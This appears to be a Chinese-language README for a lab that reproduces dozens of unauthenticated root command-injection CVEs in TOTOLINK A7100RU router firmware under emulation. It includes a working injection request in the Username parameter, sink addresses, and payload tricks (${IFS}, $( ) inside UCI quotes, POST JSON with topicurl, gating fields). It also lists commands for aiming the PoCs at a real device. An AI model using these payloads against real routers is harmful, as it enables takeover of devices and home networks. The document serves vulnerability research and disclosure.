# CVE-2026-134882 — TOTOLINK A7100RU v7.4cu.2313_B20191024

未授权远程命令注入，`/cgi-bin/cstecgi.cgi` 的 `exportOvpn` 动作，
`Username` 参数。实测以 root 执行，纯 HTTP 完成利用与回读。

**一句话**：`Username` 被直接塞进
`snprintf(cmd, 0x100, "openvpn-cert build_user %s config", value)` 然后
`system(cmd)`，无引号无过滤，`;` 就能跑命令。

```sh
# 一条命令跑完：起容器 → 抓包 → 注入 → 回读
./run-capture.sh

# 已经有环境时，只跑 PoC
python3 poc/CVE-2026-134882.py                      # 127.0.0.1:8100
python3 poc/CVE-2026-134882.py -t 192.168.1.1       # 真机，80 端口
```

## 结果

```
[*] GET     http://127.0.0.1:8099/cgi-bin/cstecgi.cgi?action=exportOvpn&type=user&Username=root;id>/usr/lib/lighttpd/web/cve134882_proof.txt;true
[*] response http=200 bytes=180 1.67s
[+] command output:
    uid=0(root) gid=0(root) groups=0(root)
[+] RESULT: unauthenticated command injection as root (exportOvpn / Username)
```

注入的命令把输出写进 lighttpd 文档根，再用一个普通 GET 取回——**回读不需要
任何设备访问**。抓包 `evidence/CVE-2026-134882.pcap` 里两条请求都在。

## 汇点（cstecgi.cgi，MIPS32r2 LE）

```asm
0x403014  getNthValueSafe(2, qs, '&', sp+0x1540, 0x80)   ; Username
0x403064  snprintf(cmd, 0x100, "openvpn-cert build_user %s config", ...)
0x40307c  system(cmd)
```

`type=server_cert` 分支是第二个同类汇点（`0x403270` 的 `%s gz` 变体），
同样可达。

## 两个会让人误判成"没漏洞"的坑

1. **payload 不能做 URL 编码。** CGI 用 `getNthValueSafe()` 切
   `QUERY_STRING`，全程不解码。发 `%3B`，到 `system()` 的是字面 `%3B`。
2. **payload 不能有空格。** 裸空格截断请求行，`%20` 也不解码。用 `${IFS}`。

这两点我第一次都踩了，表现都是"HTTP 200 但什么都没发生"。

## 环境

`yixuan/totolink-a7100ru:7.4cu.2313` — 固件原封不动的 lighttpd +
cstecgi.cgi，qemu-user 执行，`/bin/sh` 保持固件自带的 MIPS busybox
（不是宿主 shell）。三个环境障碍和解法见 `REPORT.md` §4 与 `lab/`。

## 未验证的部分

- 只做了仿真，**没有真机验证**。
- 真机上 `/usr/lib/lighttpd/web/` 是否可写**没测**（本固件 squashfs +
  overlayfs，该路径在只读 squashfs 上）。不可写的话回读要换落地点，
  注入本身不受影响。
- 授权要求判为"无"，依据是 lighttpd 配置没加载 `mod_auth` 且 CGI 自身无会话
  检查；**没有用真机上的全新会话验证过**。

细节见 `REPORT.md`，固件解包见 `EXTRACT.md`。

## 同一固件的另外 7 个 CVE（batch 2）

`REPORT-batch2.md`，探针 `probe.py`，抓包 `evidence/CVE-2026-batch2.pcap`。

| CVE | handler / 参数 | 结果 |
|---|---|---|
| 2026-6195 | setPasswordCfg / `admpass` | root RCE |
| 2026-6140 | UploadFirmwareFile / `FileName` | root RCE |
| 2026-6139 | UploadOpenVpnCert / `FileName` | root RCE |
| 2026-6155 | setWanCfg / `pppoeServiceName` | root RCE |
| 2026-6154 | setWizardCfg / `wizard` | root RCE |
| 2026-6138 | setAccessDeviceCfg / `mac` | root RCE |
| 2026-6156 | setIpQosRules / `Comment` | 未复现，`atoi()` 截断 |

```sh
./run-capture.sh        # 起容器 → 抓包 → 跑 7 条 → 汇总
```

三点和 134882 不同，都写在 `REPORT-batch2.md` 里：

1. 汇点全是 `CsteSystem`（`libcscommon.so` 的 fork+execv 包装），
   **这 7 个 handler 一个都没直接调 `system()`**，只 grep `system` 会误判全部不成立。
2. 必须 **POST JSON**（`{"topicurl":"<handler>"}`）。GET 路径会在这版固件的
   uClibc 启动段段错误，handler 主体根本跑不到 —— 用 GET 判定会漏报。
3. `uci set …="%s"` 的那三个，值被双引号包住，**`;` 不起作用，要用 `$( )`**。

## 第三批：另外 31 个 CVE

`REPORT-batch3.md`，探针 `probe2.py`，逐条产物见下节。
**本批 31 条：31 全部复现。**

## 逐条产物（三批合计）

每条 CVE 独立起容器、独立抓包，产物分三处：

```
poc/<CVE>.py                 独立 PoC，不 import 本仓库任何模块
evidence/<CVE>.pcap          这一条自己的流量（20–32 包，只含注入 + 回读）
evidence/<CVE>.pcap.sha256
cves/<CVE>/
  report.md                  汇点指令 + 格式串 + payload + 实测结果
  poc.log / transcript.txt / SHA256SUMS
```

PCAP 全部集中在 `evidence/`，PoC 全部集中在 `poc/`。

**38 复现 / 1 不成立**（共 39 条）。索引 `cves/INDEX.md` 由 `mkindex.py`
从磁盘实际内容生成，不手写。

```sh
./run-all.sh                  # 全部跑一遍：逐条起容器 + 抓包 + 判读
./run-one.sh CVE-2026-5975    # 只跑一条
python3 poc/CVE-2026-5975.py -t 192.168.1.1         # 打真机
```

交付包 `totolink-a7100ru-cves-evidence.tar.gz`（带 `.sha256`）。

probe2 的 38 行 = 本批 31 条 + 第二批 7 条回归，汇总 `PARTIAL 37 of 38`，
唯一失败的 6156 属于第二批，不在本批。

> **CVE-2026-5975 曾经被我判成"不成立"，是判错了。** `setDmzCfg` 里
> `isIpValid`/`isMacValid`（`0x42d860`/`0x42d880`）校验的是第 3 个参数
> `DMZTCPPort80`，不是 `wanIdx`；`0x42d7ec` 把 `wanIdx` **未校验**写进 UCI。
> 我先前把 `ip` 填成 `1.1.1.1`，请求返回 500，写入根本没跑到。留空 `ip`、
> `enable=1`，`$( )` 直接以 root 落地。详见 `REPORT-batch3.md` §3。

这一批最重要的发现：**`Uci_Set_Str` 内部就调 `CsteSystem`**（fork +
`execv("/bin/sh",{"sh","-c",…})`），所以任何把参数写进 UCI 的 handler 都是
命令注入。只看 handler 自己有没有 `system` 会漏掉 21 个。UCI 拼的是
`uci set -c …="%s"`，值在双引号里 —— `;` 无效，必须 `$( )`。

## 第四批：2022–2023 的 28 条（+1 条不属于本设备）

`REPORT-batch4.md`，探针 `probe3.py`，PoC 在 `poc-batch4/`。

**10 EXACT / 10 仅 handler 可注入 / 8 未复现。**
另有 CVE-2026-5674 属于 PipeWire（Flatpak 沙箱逃逸），与本设备无关。

> 复核后 3 条翻案（2022-28578、2022-44844、2022-28580）：它们缺的是门控字段
> （`Enabled=1` / `enable=1`），不给就提前返回、一个参数都不读，看起来和
> "没有漏洞"完全一样。这是本批第二次栽在同一个坑上。

这批和前几批最大的不同：**CVE 记录里的参数名不可信**。记录写
`setOpenVpnCfg / pass`，二进制里根本没有 `pass`；记录写
`setWiFiSignalCfg / wscDisabled`，二进制读的是 `wifiIdx` / `signalLevel`。
照记录发请求只能到 3/28；参数名改为从 `websGetVar` 调用点读出后到 17/28。

判定分两级：

- **EXACT**（10）记录所指参数落地成 root —— 按记录复现成立
- **HANDLER**（10）记录的参数不落地，但同 handler 别的参数落地 ——
  证明 handler 可注入，**没有**证明该 CVE 的具体主张

8 条未复现都核到了指令，例如 `setWiFiSignalCfg` 写进 UCI 的是硬编码常量
`100`/`35`/`75`，`signalLevel` 只做 `atoi` 分支；`delStaticDhcpRules` 的
`province`/`city` 等参数该 handler 一次都没读，它读的是 `delRule%d`。

**20 条有产出的，每条一份独立 PCAP**，在 `evidence/<CVE>.pcap`：

```sh
./run-all-batch4.sh                       # 逐条起容器 + 抓包 + 跑 PoC（20 of 20）
./run-one-batch4.sh CVE-2026-5678         # 只跑一条
python3 probe3.py 127.0.0.1:8200          # 全部 28 条判定
python3 poc-batch4/CVE-2026-5678.py       # 单条 PoC
```
